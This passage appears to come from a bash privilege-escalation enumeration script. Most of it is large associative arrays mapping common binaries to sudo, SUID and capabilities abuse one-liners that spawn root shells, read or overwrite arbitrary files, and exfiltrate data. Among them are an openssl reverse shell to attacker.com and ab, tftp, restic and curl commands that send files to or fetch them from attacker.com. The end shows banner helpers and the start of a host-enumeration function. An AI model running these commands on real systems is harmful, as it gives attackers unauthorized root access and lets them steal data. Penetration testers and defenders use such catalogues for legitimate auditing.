</interface>\n  </devices>\n</domain>\nEOF\nsudo virsh -c qemu:///system create $TF\nvirsh -c qemu:///system destroy x\n' ['latex']='sudo latex '\''\documentclass{article}\usepackage{verbatim}\begin{document}\verbatiminput{file_to_read}\end{document}'\''\nstrings article.dvi\n\n\nsudo latex --shell-escape '\''\documentclass{article}\begin{document}\immediate\write18{/bin/sh}\end{document}'\''\n' ['service']='sudo service ../../bin/sh' ['cat']='LFILE=file_to_read\nsudo cat "$LFILE"' ['dotnet']='sudo dotnet fsi\nSystem.Diagnostics.Process.Start("/bin/sh").WaitForExit();;' ['byebug']='TF=$(mktemp)\necho '\''system("/bin/sh")'\'' > $TF\nsudo byebug $TF\ncontinue' ['nice']='sudo nice /bin/sh' ['cabal']='sudo cabal exec -- /bin/sh' ['bundle']='sudo bundle help\n!/bin/sh' ['crash']='sudo crash -h\n!sh' ['torify']='sudo torify /bin/sh' ['ghc']='sudo ghc -e '\''System.Process.callCommand "/bin/sh"'\''' ['ncftp']='sudo ncftp\n!/bin/sh' ['install']='LFILE=file_to_change\nTF=$(mktemp)\nsudo install -m 6777 $LFILE $TF' ['man']='sudo man man\n!/bin/sh' ['ascii85']='LFILE=file_to_read\nsudo ascii85 "$LFILE" | ascii85 --decode' ['dialog']='LFILE=file_to_read\nsudo dialog --textbox "$LFILE" 0 0' ['opkg']='sudo opkg install x_1.0_all.deb' ['apt-get']='sudo apt-get changelog apt\n!/bin/sh\n\n\nTF=$(mktemp)\necho '\''Dpkg::Pre-Invoke {"/bin/sh;false"}'\'' > $TF\nsudo apt-get install -c $TF sl\n\n\nsudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh' ['dmsetup']='sudo dmsetup create base <<EOF\n0 3534848 linear /dev/loop0 94208\nEOF\nsudo dmsetup ls --exec '\''/bin/sh -s'\''\n' ['hd']='LFILE=file_to_read\nsudo hd "$LFILE"' ['make']='COMMAND='\''/bin/sh'\''\nsudo make -s --eval=$'\''x:\n\t-'\''"$COMMAND"' ['crontab']='sudo crontab -e' ['strace']='sudo strace -o /dev/null /bin/sh' ['ptx']='LFILE=file_to_read\nsudo ptx -w 5000 "$LFILE"' ['tee']='LFILE=file_to_write\necho DATA | sudo tee -a "$LFILE"' ['nm']='LFILE=file_to_read\nsudo nm @$LFILE' ['ash']='sudo ash' ['sqlite3']='sudo sqlite3 /dev/null '\''.shell /bin/sh'\''' ['neofetch']='TF=$(mktemp)\necho '\''exec /bin/sh'\'' >$TF\nsudo neofetch --config $TF' ['csplit']='LFILE=file_to_read\ncsplit $LFILE 1\ncat xx01' ['sudo']='sudo sudo /bin/sh' ['ab']='URL=http://attacker.com/\nLFILE=file_to_send\nsudo ab -p $LFILE $URL' ['journalctl']='sudo journalctl\n!/bin/sh' ['iftop']='sudo iftop\n!/bin/sh' ['nroff']='TF=$(mktemp -d)\necho '\''#!/bin/sh'\'' > $TF/groff\necho '\''/bin/sh'\'' >> $TF/groff\nchmod +x $TF/groff\nsudo GROFF_BIN_PATH=$TF nroff' ['unexpand']='LFILE=file_to_read\nsudo unexpand -t99999999 "$LFILE"' ['chown']='LFILE=file_to_change\nsudo chown $(id -un):$(id -gn) $LFILE' ['git']='sudo PAGER='\''sh -c "exec sh 0<&1"'\'' git -p help\n\nsudo git -p help config\n!/bin/sh\n\n\nsudo git branch --help config\n!/bin/sh\n\n\nTF=$(mktemp -d)\ngit init "$TF"\necho '\''exec /bin/sh 0<&2 1>&2'\'' >"$TF/.git/hooks/pre-commit.sample"\nmv "$TF/.git/hooks/pre-commit.sample" "$TF/.git/hooks/pre-commit"\nsudo git -C "$TF" commit --allow-empty -m x\n\n\nTF=$(mktemp -d)\nln -s /bin/sh "$TF/git-x"\nsudo git "--exec-path=$TF" x\n' ['zathura']='sudo zathura\n:! /bin/sh -c '\''exec /bin/sh 0<&1'\''' ['mv']='LFILE=file_to_write\nTF=$(mktemp)\necho "DATA" > $TF\nsudo mv $TF $LFILE' ['genie']='sudo genie -c '\''/bin/sh'\''' ['view']='sudo view -c '\'':!/bin/sh'\''\n\nsudo view -c '\'':py import os; os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''\n\nsudo view -c '\'':lua os.execute("reset; exec sh")'\''' ['watch']='sudo watch -x sh -c '\''reset; exec sh 1>&0 2>&0'\''' ['arj']='TF=$(mktemp -d)\nLFILE=file_to_write\nLDIR=where_to_write\necho DATA >"$TF/$LFILE"\narj a "$TF/a" "$TF/$LFILE"\nsudo arj e "$TF/a" $LDIR\n' ['ginsh']='sudo ginsh\n!/bin/sh' ['mail']='sudo mail --exec='\''!/bin/sh'\''' ['dpkg']='sudo dpkg -l\n!/bin/sh\n\n\nsudo dpkg -i x_1.0_all.deb' ['alpine']='LFILE=file_to_read\nsudo alpine -F "$LFILE"' ['ascii-xfr']='LFILE=file_to_read\nsudo ascii-xfr -ns "$LFILE"' ['soelim']='LFILE=file_to_read\nsudo soelim "$LFILE"' ['column']='LFILE=file_to_read\nsudo column $LFILE' ['pg']='sudo pg /etc/profile\n!/bin/sh\n' ['tail']='LFILE=file_to_read\nsudo tail -c1G "$LFILE"' ['7z']='LFILE=file_to_read\nsudo 7z a -ttar -an -so $LFILE | 7z e -ttar -si -so' ['msgcat']='LFILE=file_to_read\nsudo msgcat -P $LFILE\n' ['troff']='LFILE=file_to_read\nsudo troff $LFILE' ['run-parts']='sudo run-parts --new-session --regex '\''^sh$'\'' /bin' ['tdbtool']='sudo tdbtool\n! /bin/sh\n' ['timeout']='sudo timeout --foreground 7d /bin/sh' ['jq']='LFILE=file_to_read\nsudo jq -Rr . "$LFILE"' ['psftp']='sudo psftp\n!/bin/sh' ['rpmdb']='sudo rpmdb --eval '\''%(/bin/sh 1>&2)'\''' ['vipw']='sudo vipw' ['cowsay']='TF=$(mktemp)\necho '\''exec "/bin/sh";'\'' >$TF\nsudo cowsay -f $TF x' ['links']='LFILE=file_to_read\nsudo links "$LFILE"' ['dash']='sudo dash' ['stdbuf']='sudo stdbuf -i0 /bin/sh' ['uudecode']='LFILE=file_to_read\nsudo uuencode "$LFILE" /dev/stdout | uudecode' ['aa-exec']='sudo aa-exec /bin/sh' ['octave']='sudo octave-cli --eval '\''system("/bin/sh")'\''' ['nmap']='TF=$(mktemp)\necho '\''os.execute("/bin/sh")'\'' > $TF\nsudo nmap --script=$TF\n\n\nsudo nmap --interactive\nnmap> !sh\n' ['bc']='LFILE=file_to_read\nsudo bc -s $LFILE\nquit\n' ['fping']='LFILE=file_to_read\nsudo fping -f $LFILE' ['check_log']='LFILE=file_to_write\nINPUT=input_file\nsudo check_log -F $INPUT -O $LFILE' ['scanmem']='sudo scanmem\nshell /bin/sh' ['elvish']='sudo elvish' ['sshpass']='sudo sshpass /bin/sh' ['tar']='sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh' ['check_ssl_cert']='COMMAND=id\nOUTPUT=output_file\nTF=$(mktemp)\necho "$COMMAND | tee $OUTPUT" > $TF\nchmod +x $TF\numask 022\ncheck_ssl_cert --curl-bin $TF -H example.net\ncat $OUTPUT' ['check_raid']='LFILE=file_to_read\nsudo check_raid --extra-opts=@$LFILE' ['ldconfig']='TF=$(mktemp -d)\necho "$TF" > "$TF/conf"\n# move malicious libraries in $TF\nsudo ldconfig -f "$TF/conf"\n' ['xmodmap']='LFILE=file_to_read\nsudo xmodmap -v $LFILE' ['unsquashfs']='sudo unsquashfs shell\n./squashfs-root/sh -p\n' ['julia']='sudo julia -e '\''run(`/bin/sh`)'\''' ['multitime']='sudo multitime /bin/sh' ['pr']='LFILE=file_to_read\npr -T $LFILE' ['ansible-playbook']='TF=$(mktemp)\necho '\''[{hosts: localhost, tasks: [shell: /bin/sh </dev/tty >/dev/tty 2>/dev/tty]}]'\'' >$TF\nsudo ansible-playbook $TF' ['psql']='psql\n\?\n!/bin/sh' ['zip']='TF=$(mktemp -u)\nsudo zip $TF /etc/hosts -T -TT '\''sh #'\''\nsudo rm $TF\n' ['sort']='LFILE=file_to_read\nsudo sort -m "$LFILE"' ['pandoc']='TF=$(mktemp)\necho '\''os.execute("/bin/sh")'\'' >$TF\nsudo pandoc -L $TF /dev/null' ['xmore']='LFILE=file_to_read\nsudo xmore $LFILE' ['rpmverify']='sudo rpmverify --eval '\''%(/bin/sh 1>&2)'\''' ['tex']='sudo tex --shell-escape '\''\write18{/bin/sh}\end'\''\n' ['xdotool']='sudo xdotool exec --sync /bin/sh' ['gcloud']='sudo gcloud help\n!/bin/sh' ['php']='CMD="/bin/sh"\nsudo php -r "system('\''$CMD'\'');"\n' ['setlock']='sudo setlock - /bin/sh' ['espeak']='LFILE=file_to_read\nsudo espeak -qXf "$LFILE"' ['wireshark']='PORT=4444\nsudo wireshark -c 1 -i lo -k -f "udp port $PORT" &\necho '\''DATA'\'' | nc -u 127.127.127.127 "$PORT"' ['choom']='sudo choom -n 0 /bin/sh' ['uuencode']='LFILE=file_to_read\nsudo uuencode "$LFILE" /dev/stdout | uudecode' ['cmp']='LFILE=file_to_read\nsudo cmp $LFILE /dev/zero -b -l' ['dc']='sudo dc -e '\''!/bin/sh'\''' ['ansible-test']='sudo ansible-test shell' ['bundler']='sudo bundler help\n!/bin/sh' ['mosquitto']='LFILE=file_to_read\nsudo mosquitto -c "$LFILE"' ['sysctl']='COMMAND='\''/bin/sh -c id>/tmp/id'\''\nsudo sysctl "kernel.core_pattern=|$COMMAND"\nsleep 9999 &\nkill -QUIT $!\ncat /tmp/id' ['slsh']='sudo slsh -e '\''system("/bin/sh")'\''' ['hexdump']='LFILE=file_to_read\nsudo hexdump -C "$LFILE"' ['red']='sudo red file_to_write\na\nDATA\n.\nw\nq' ['distcc']='sudo distcc /bin/sh' ['ltrace']='sudo ltrace -b -L /bin/sh' ['eb']='sudo eb logs\n!/bin/sh' ['rev']='LFILE=file_to_read\nsudo rev $LFILE | rev' ['csh']='sudo csh' ['redcarpet']='LFILE=file_to_read\nsudo redcarpet "$LFILE"')
declare -A SUID_EXPLOITS=(['vigr']='./vigr' ['msguniq']='LFILE=file_to_read\n./msguniq -P $LFILE' ['gdb']='./gdb -nx -ex '\''python import os; os.execl("/bin/sh", "sh", "-p")'\'' -ex quit' ['ip']='LFILE=file_to_read\n./ip -force -batch "$LFILE"\n\n\n./ip netns add foo\n./ip netns exec foo /bin/sh -p\n./ip netns delete foo\n' ['dig']='LFILE=file_to_read\n./dig -f $LFILE' ['python']='./python -c '\''import os; os.execl("/bin/sh", "sh", "-p")'\''' ['nohup']='./nohup /bin/sh -p -c "sh -p <$(tty) >$(tty) 2>$(tty)"' ['ld.so']='./ld.so /bin/sh -p' ['ssh-keygen']='./ssh-keygen -D ./lib.so' ['bridge']='LFILE=file_to_read\n./bridge -b "$LFILE"\n' ['rsync']='./rsync -e '\''sh -p -c "sh 0<&2 1>&2"'\'' 127.0.0.1:/dev/null' ['paste']='LFILE=file_to_read\npaste $LFILE\n' ['tbl']='LFILE=file_to_read\n./tbl $LFILE\n' ['more']='./more file_to_read' ['busctl']='./busctl set-property org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager LogLevel s debug --address=unixexec:path=/bin/sh,argv1=-pc,argv2='\''/bin/sh -p -i 0<&2 1>&2'\''' ['kubectl']='LFILE=dir_to_serve\n./kubectl proxy --address=0.0.0.0 --port=4444 --www=$LFILE --www-prefix=/x/\n' ['restic']='RHOST=attacker.com\nRPORT=12345\nLFILE=file_or_dir_to_get\nNAME=backup_name\n./restic backup -r "rest:http://$RHOST:$RPORT/$NAME" "$LFILE"' ['mawk']='LFILE=file_to_read\n./mawk '\''//'\'' "$LFILE"\n' ['minicom']='./minicom -D /dev/null' ['less']='./less file_to_read' ['look']='LFILE=file_to_read\n./look '\'''\'' "$LFILE"\n' ['chroot']='./chroot / /bin/sh -p\n' ['ssh-keyscan']='LFILE=file_to_read\n./ssh-keyscan -f $LFILE\n' ['ss']='LFILE=file_to_read\n./ss -a -F $LFILE\n' ['ksshell']='LFILE=file_to_read\n./ksshell -i $LFILE\n' ['iconv']='LFILE=file_to_read\n./iconv -f 8859_1 -t 8859_1 "$LFILE"\n' ['nl']='LFILE=file_to_read\n./nl -bn -w1 -s '\'''\'' $LFILE\n' ['cupsfilter']='LFILE=file_to_read\n./cupsfilter -i application/octet-stream -m application/octet-stream $LFILE' ['head']='LFILE=file_to_read\n./head -c1G "$LFILE"\n' ['xxd']='LFILE=file_to_read\n./xxd "$LFILE" | xxd -r\n' ['sed']='LFILE=file_to_read\n./sed -e '\'''\'' "$LFILE"\n' ['ispell']='./ispell /etc/passwd\n!/bin/sh -p\n' ['jrunscript']='./jrunscript -e "exec('\''/bin/sh -pc \$@|sh\${IFS}-p _ echo sh -p <$(tty) >$(tty) 2>$(tty)'\'')"' ['openvpn']='./openvpn --dev null --script-security 2 --up '\''/bin/sh -p -c "sh -p"'\''\n\n\nLFILE=file_to_read\n./openvpn --config "$LFILE"\n' ['setarch']='./setarch $(arch) /bin/sh -p' ['xargs']='./xargs -a /dev/null sh -p' ['bzip2']='LFILE=file_to_read\n./bzip2 -c $LFILE | bzip2 -d\n' ['msgmerge']='LFILE=file_to_read\n./msgmerge -P $LFILE /dev/null' ['start-stop-daemon']='./start-stop-daemon -n $RANDOM -S -x /bin/sh -- -p' ['tclsh']='./tclsh\nexec /bin/sh -p <@stdin >@stdout 2>@stderr\n' ['as']='LFILE=file_to_read\n./as @$LFILE\n' ['perl']='./perl -e '\''exec "/bin/sh";'\''' ['yash']='./yash' ['debugfs']='./debugfs\n!/bin/sh\n' ['tic']='LFILE=file_to_read\n./tic -C "$LFILE"\n' ['base64']='LFILE=file_to_read\n./base64 "$LFILE" | base64 --decode\n' ['efax']='LFILE=file_to_read\n./efax -d "$LFILE"\n' ['zsoelim']='LFILE=file_to_read\n./zsoelim "$LFILE"\n' ['vim']='./vim -c '\'':py import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'\''' ['rvim']='./rvim -c '\'':py import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'\''' ['ar']='TF=$(mktemp -u)\nLFILE=file_to_read\n./ar r "$TF" "$LFILE"\ncat "$TF"\n' ['fold']='LFILE=file_to_read\n./fold -w99999999 "$LFILE"\n' ['awk']='LFILE=file_to_read\n./awk '\''//'\'' "$LFILE"\n' ['node']='./node -e '\''require("child_process").spawn("/bin/sh", ["-p"], {stdio: [0, 1, 2]})'\''\n' ['find']='./find . -exec /bin/sh -p \; -quit' ['ntpdate']='LFILE=file_to_read\n./ntpdate -a x -k $LFILE -d localhost' ['w3m']='LFILE=file_to_read\n./w3m "$LFILE" -dump\n' ['base32']='LFILE=file_to_read\nbase32 "$LFILE" | base32 --decode\n' ['zsh']='./zsh' ['basez']='LFILE=file_to_read\n./basez "$LFILE" | basez --decode\n' ['unzip']='./unzip -K shell.zip\n./sh -p' ['fmt']='LFILE=file_to_read\n./fmt -999 "$LFILE"\n' ['pexec']='./pexec /bin/sh -p' ['gzip']='LFILE=file_to_read\n./gzip -f $LFILE -t\n' ['chmod']='LFILE=file_to_change\n./chmod 6777 $LFILE\n' ['env']='./env /bin/sh -p' ['readelf']='LFILE=file_to_read\n./readelf -a @$LFILE\n' ['diff']='LFILE=file_to_read\n./diff --line-format=%L /dev/null $LFILE\n' ['dd']='LFILE=file_to_write\necho "data" | ./dd of=$LFILE\n' ['ed']='./ed file_to_read\n,p\nq\n' ['msgconv']='LFILE=file_to_read\n./msgconv -P $LFILE' ['nft']='LFILE=file_to_read\n./nft -f "$LFILE"\n' ['highlight']='LFILE=file_to_read\n./highlight --no-doc --failsafe "$LFILE"\n' ['comm']='LFILE=file_to_read\ncomm $LFILE /dev/null 2>/dev/null\n' ['genisoimage']='LFILE=file_to_read\n./genisoimage -sort "$LFILE"\n' ['lua']='lua -e '\''local f=io.open("file_to_read", "rb"); print(f:read("*a")); io.close(f);'\''' ['aspell']='LFILE=file_to_read\n./aspell -c "$LFILE"\n' ['cut']='LFILE=file_to_read\n./cut -d "" -f1 "$LFILE"\n' ['rview']='./rview -c '\'':py import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'\''' ['unshare']='./unshare -r /bin/sh' ['pidstat']='COMMAND=id\n./pidstat -e $COMMAND' ['gcore']='./gcore $PID' ['openssl']='RHOST=attacker.com\nRPORT=12345\nmkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | ./openssl s_client -quiet -connect $RHOST:$RPORT > /tmp/s; rm /tmp/s\n\n\nLFILE=file_to_write\necho DATA | openssl enc -out "$LFILE"\n' ['fish']='./fish' ['rtorrent']='echo "execute = /bin/sh,-p,-c,\"/bin/sh -p <$(tty) >$(tty) 2>$(tty)\"" >~/.rtorrent.rc\n./rtorrent' ['dosbox']='LFILE='\''\path\to\file_to_write'\''\n./dosbox -c '\''mount c /'\'' -c "echo DATA >c:$LFILE" -c exit\n' ['atobm']='LFILE=file_to_read\n./atobm $LFILE 2>&1 | awk -F "'\''" '\''{printf "%s", $2}'\''' ['clamscan']='LFILE=file_to_read\nTF=$(mktemp -d)\ntouch $TF/empty.yara\n./clamscan --no-summary -d $TF -f $LFILE 2>&1 | sed -nE '\''s/^(.*): No such file or directory$/\1/p'\''\n' ['tftp']='RHOST=attacker.com\n./tftp $RHOST\nput file_to_send\n' ['ksh']='./ksh -p' ['ionice']='./ionice /bin/sh -p' ['od']='LFILE=file_to_read\n./od -An -c -w9999 "$LFILE"\n' ['softlimit']='./softlimit /bin/sh -p' ['cp']='LFILE=file_to_write\necho "DATA" | ./cp /dev/stdin "$LFILE"\n\n\nLFILE=file_to_write\nTF=$(mktemp)\necho "DATA" > $TF\n./cp $TF $LFILE\n\n\nLFILE=file_to_change\n./cp --attributes-only --preserve=all ./cp "$LFILE"\n' ['emacs']='./emacs -Q -nw --eval '\''(term "/bin/sh -p")'\''' ['capsh']='./capsh --gid=0 --uid=0 --' ['vagrant']='cd $(mktemp -d)\necho '\''exec "/bin/sh -p"'\'' > Vagrantfile\nvagrant up' ['hping3']='./hping3\n/bin/sh -p\n' ['gimp']='./gimp -idf --batch-interpreter=python-fu-eval -b '\''import os; os.execl("/bin/sh", "sh", "-p")'\''' ['gawk']='LFILE=file_to_read\n./gawk '\''//'\'' "$LFILE"\n' ['bash']='./bash -p' ['wget']='TF=$(mktemp)\nchmod +x $TF\necho -e '\''#!/bin/sh -p\n/bin/sh -p 1>&0'\'' >$TF\n./wget --use-askpass=$TF 0\n' ['arp']='LFILE=file_to_read\n./arp -v -f "$LFILE"\n' ['systemctl']='TF=$(mktemp).service\necho '\''[Service]\nType=oneshot\nExecStart=/bin/sh -c "id > /tmp/output"\n[Install]\nWantedBy=multi-user.target'\'' > $TF\n./systemctl link $TF\n./systemctl enable --now $TF\n' ['terraform']='./terraform console\nfile("file_to_read")' ['rc']='./rc -c '\''/bin/sh -p'\''' ['busybox']='./busybox sh' ['logsave']='./logsave /dev/null /bin/sh -i -p' ['jjs']='echo "Java.type('\''java.lang.Runtime'\'').getRuntime().exec('\''/bin/sh -pc \$@|sh\${IFS}-p _ echo sh -p <$(tty) >$(tty) 2>$(tty)'\'').waitFor()" | ./jjs' ['shuf']='LFILE=file_to_write\n./shuf -e DATA -o "$LFILE"\n' ['sash']='./sash' ['msgfilter']='echo x | ./msgfilter -P /bin/sh -p -c '\''/bin/sh -p 0<&2 1>&2; kill $PPID'\''' ['cpio']='LFILE=file_to_read\nTF=$(mktemp -d)\necho "$LFILE" | ./cpio -R $UID -dp $TF\ncat "$TF/$LFILE"\n\n\nLFILE=file_to_write\nLDIR=where_to_write\necho DATA >$LFILE\necho $LFILE | ./cpio -R 0:0 -p $LDIR\n' ['eqn']='LFILE=file_to_read\n./eqn "$LFILE"\n' ['flock']='./flock -u / /bin/sh -p' ['tac']='LFILE=file_to_read\n./tac -s '\''RANDOM'\'' "$LFILE"\n' ['taskset']='./taskset 1 /bin/sh -p' ['rlwrap']='./rlwrap -H /dev/null /bin/sh -p' ['msgattrib']='LFILE=file_to_read\n./msgattrib -P $LFILE' ['expand']='LFILE=file_to_read\n./expand "$LFILE"\n' ['agetty']='./agetty -o -p -l /bin/sh -a root tty' ['basenc']='LFILE=file_to_read\nbasenc --base64 $LFILE | basenc -d --base64\n' ['curl']='URL=http://attacker.com/file_to_get\nLFILE=file_to_save\n./curl $URL -o $LFILE\n' ['whiptail']='LFILE=file_to_read\n./whiptail --textbox --scrolltext "$LFILE" 0 0\n' ['wc']='LFILE=file_to_read\n./wc --files0-from "$LFILE"\n' ['gtester']='TF=$(mktemp)\necho '\''#!/bin/sh -p'\'' > $TF\necho '\''exec /bin/sh -p 0<&1'\'' >> $TF\nchmod +x $TF\nsudo gtester -q $TF' ['perf']='./perf stat /bin/sh -p\n' ['expect']='./expect -c '\''spawn /bin/sh -p;interact'\''' ['time']='./time /bin/sh -p' ['file']='LFILE=file_to_read\n./file -f $LFILE\n' ['grep']='LFILE=file_to_read\n./grep '\'''\'' $LFILE\n' ['join']='LFILE=file_to_read\n./join -a 2 /dev/null $LFILE\n' ['nasm']='LFILE=file_to_read\n./nasm -@ $LFILE\n' ['setfacl']='LFILE=file_to_change\nUSER=somebody\n./setfacl -m u:$USER:rwx $LFILE\n' ['csvtool']='LFILE=file_to_read\n./csvtool trim t $LFILE\n' ['ssh-agent']='./ssh-agent /bin/ -p' ['docker']='./docker run -v /:/mnt --rm -it alpine chroot /mnt sh' ['strings']='LFILE=file_to_read\n./strings "$LFILE"\n' ['update-alternatives']='LFILE=/path/to/file_to_write\nTF=$(mktemp)\necho DATA >$TF\n./update-alternatives --force --install "$LFILE" x "$TF" 0' ['varnishncsa']='LFILE=file_to_write\n./varnishncsa -g request -q '\''ReqURL ~ "/xxx"'\'' -F '\''%{yyy}i'\'' -w "$LFILE"' ['nawk']='LFILE=file_to_read\n./nawk '\''//'\'' "$LFILE"\n' ['date']='LFILE=file_to_read\n./date -f $LFILE\n' ['cpulimit']='./cpulimit -l 100 -f -- /bin/sh -p' ['ul']='LFILE=file_to_read\n./ul "$LFILE"\n' ['xz']='LFILE=file_to_read\n./xz -c "$LFILE" | xz -d\n' ['uniq']='LFILE=file_to_read\n./uniq "$LFILE"\n' ['vimdiff']='./vimdiff -c '\'':py import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'\''' ['cat']='LFILE=file_to_read\n./cat "$LFILE"\n' ['nice']='./nice /bin/sh -p' ['cabal']='./cabal exec -- /bin/sh -p' ['ncftp']='./ncftp\n!/bin/sh -p\n' ['install']='LFILE=file_to_change\nTF=$(mktemp)\n./install -m 6777 $LFILE $TF\n' ['dialog']='LFILE=file_to_read\n./dialog --textbox "$LFILE" 0 0\n' ['dmsetup']='./dmsetup create base <<EOF\n0 3534848 linear /dev/loop0 94208\nEOF\n./dmsetup ls --exec '\''/bin/sh -p -s'\''' ['hd']='LFILE=file_to_read\n./hd "$LFILE"\n' ['make']='COMMAND='\''/bin/sh -p'\''\n./make -s --eval=$'\''x:\n\t-'\''"$COMMAND"\n' ['strace']='./strace -o /dev/null /bin/sh -p' ['ptx']='LFILE=file_to_read\n./ptx -w 5000 "$LFILE"\n' ['tee']='LFILE=file_to_write\necho DATA | ./tee -a "$LFILE"\n' ['nm']='LFILE=file_to_read\n./nm @$LFILE\n' ['ash']='./ash' ['sqlite3']='LFILE=file_to_read\nsqlite3 << EOF\nCREATE TABLE t(line TEXT);\n.import $LFILE t\nSELECT * FROM t;\nEOF\n' ['csplit']='LFILE=file_to_read\ncsplit $LFILE 1\ncat xx01\n' ['ab']='URL=http://attacker.com/\nLFILE=file_to_send\n./ab -p $LFILE $URL\n' ['unexpand']='LFILE=file_to_read\n./unexpand -t99999999 "$LFILE"\n' ['chown']='LFILE=file_to_change\n./chown $(id -un):$(id -gn) $LFILE\n' ['mv']='LFILE=file_to_write\nTF=$(mktemp)\necho "DATA" > $TF\n./mv $TF $LFILE\n' ['genie']='./genie -c '\''/bin/sh'\''' ['view']='./view -c '\'':py import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'\''' ['watch']='./watch -x sh -p -c '\''reset; exec sh -p 1>&0 2>&0'\''' ['arj']='TF=$(mktemp -d)\nLFILE=file_to_write\nLDIR=where_to_write\necho DATA >"$TF/$LFILE"\narj a "$TF/a" "$TF/$LFILE"\n./arj e "$TF/a" $LDIR' ['alpine']='LFILE=file_to_read\n./alpine -F "$LFILE"\n' ['ascii-xfr']='LFILE=file_to_read\n./ascii-xfr -ns "$LFILE"\n' ['soelim']='LFILE=file_to_read\n./soelim "$LFILE"\n' ['column']='LFILE=file_to_read\n./column $LFILE\n' ['pg']='./pg file_to_read' ['tail']='LFILE=file_to_read\n./tail -c1G "$LFILE"\n' ['msgcat']='LFILE=file_to_read\n./msgcat -P $LFILE' ['troff']='LFILE=file_to_read\n./troff $LFILE\n' ['run-parts']='./run-parts --new-session --regex '\''^sh$'\'' /bin --arg='\''-p'\''' ['timeout']='./timeout 7d /bin/sh -p' ['jq']='LFILE=file_to_read\n./jq -Rr . "$LFILE"\n' ['vipw']='./vipw' ['links']='LFILE=file_to_read\n./links "$LFILE"\n' ['dash']='./dash -p' ['stdbuf']='./stdbuf -i0 /bin/sh -p' ['uudecode']='LFILE=file_to_read\nuuencode "$LFILE" /dev/stdout | uudecode\n' ['aa-exec']='./aa-exec /bin/sh -p' ['nmap']='LFILE=file_to_write\n./nmap -oG=$LFILE DATA' ['bc']='LFILE=file_to_read\n./bc -s $LFILE\nquit' ['scanmem']='./scanmem\nshell /bin/sh\n' ['elvish']='./elvish' ['sshpass']='./sshpass /bin/sh -p' ['xmodmap']='LFILE=file_to_read\n./xmodmap -v $LFILE\n' ['unsquashfs']='./unsquashfs shell\n./squashfs-root/sh -p' ['julia']='./julia -e '\''run(`/bin/sh -p`)'\''\n' ['multitime']='./multitime /bin/sh -p' ['pr']='LFILE=file_to_read\npr -T $LFILE\n' ['sort']='LFILE=file_to_read\n./sort -m "$LFILE"\n' ['pandoc']='LFILE=file_to_write\necho DATA | ./pandoc -t plain -o "$LFILE"\n' ['xmore']='LFILE=file_to_read\n./xmore $LFILE\n' ['xdotool']='./xdotool exec --sync /bin/sh -p' ['php']='CMD="/bin/sh"\n./php -r "pcntl_exec('\''/bin/sh'\'', ['\''-p'\'']);"\n' ['setlock']='./setlock - /bin/sh -p' ['espeak']='LFILE=file_to_read\n./espeak -qXf "$LFILE"\n' ['choom']='./choom -n 0 -- /bin/sh -p' ['uuencode']='LFILE=file_to_read\nuuencode "$LFILE" /dev/stdout | uudecode\n' ['cmp']='LFILE=file_to_read\n./cmp $LFILE /dev/zero -b -l\n' ['mosquitto']='LFILE=file_to_read\n./mosquitto -c "$LFILE"\n' ['sysctl']='COMMAND='\''/bin/sh -c id>/tmp/id'\''\n./sysctl "kernel.core_pattern=|$COMMAND"\nsleep 9999 &\nkill -QUIT $!\ncat /tmp/id\n' ['hexdump']='LFILE=file_to_read\n./hexdump -C "$LFILE"\n' ['distcc']='./distcc /bin/sh -p' ['rev']='LFILE=file_to_read\n./rev $LFILE | rev\n' ['csh']='./csh -b')
declare -A CAPABILITIES_EXPLOITS=(['gdb']='./gdb -nx -ex '\''python import os; os.setuid(0)'\'' -ex '\''!sh'\'' -ex quit' ['python']='./python -c '\''import os; os.setuid(0); os.system("/bin/sh")'\''' ['perl']='./perl -e '\''use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'\''' ['vim']='./vim -c '\'':py import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''' ['rvim']='./rvim -c '\'':py import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''' ['node']='./node -e '\''process.setuid(0); require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'\''' ['rview']='./rview -c '\'':py import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''' ['ruby']='./ruby -e '\''Process::Sys.setuid(0); exec "/bin/sh"'\''' ['vimdiff']='./vimdiff -c '\'':py import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''' ['view']='./view -c '\'':py import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''' ['php']='CMD="/bin/sh"\n./php -r "posix_setuid(0); system('\''$CMD'\'');"\n')

# ---------------------------
# Printing the Heading Banner for each Heading
# ---------------------------
print_heading() {
	local title="$1"
	local total_width=85
	local dash_count=$(( total_width - 2 ))
	local title_len=${#title}

	if (( title_len + 4 > dash_count )); then
		dash_count=$(( title_len + 4 ))
		total_width=$(( dash_count + 2 ))
	fi

	echo -n '+'; printf '%0.s-' $(seq 1 "$dash_count"); echo '+'
	local pad_left pad_right
	pad_left=$(( (dash_count - title_len) / 2 ))
	pad_right=$(( dash_count - title_len - pad_left ))
	printf "|%*s%b%s%b%*s|\n" "$pad_left" "" "$BLUE" "$title" "$RESET" "$pad_right" ""
	echo -n '+'; printf '%0.s-' $(seq 1 "$dash_count"); echo '+'
}

# ---------------------------
# A Function to print Basic System Information.
# ---------------------------
print_basic_system_info() {
	print_heading "BASIC HOST/SYSTEM INFORMATION & ENUMERATION"

	# User id, current user, and Hostname
	colored_kv "User ID (id):" "$(id)"
	colored_kv "Current User (whoami):" "$(whoami)"
	colored_kv "Hostname:" "$(hostname)"
	colored_kv "Fully Qualified Hostname:" "$(hostname -f 2>/dev/null || echo "N/A")"
	colored_kv "Domain Name:" "$(dnsdomainname 2>/dev/null || echo "N/A")"

	# IP addresses (print each on its own colored line)
	local ips
	ips=$(ip a | awk '/inet / && $2 !~ /^127/ { print $2 }')
	if [[ -n "$ips" ]]; then
	  colored_kv "IP Addresses:" ""
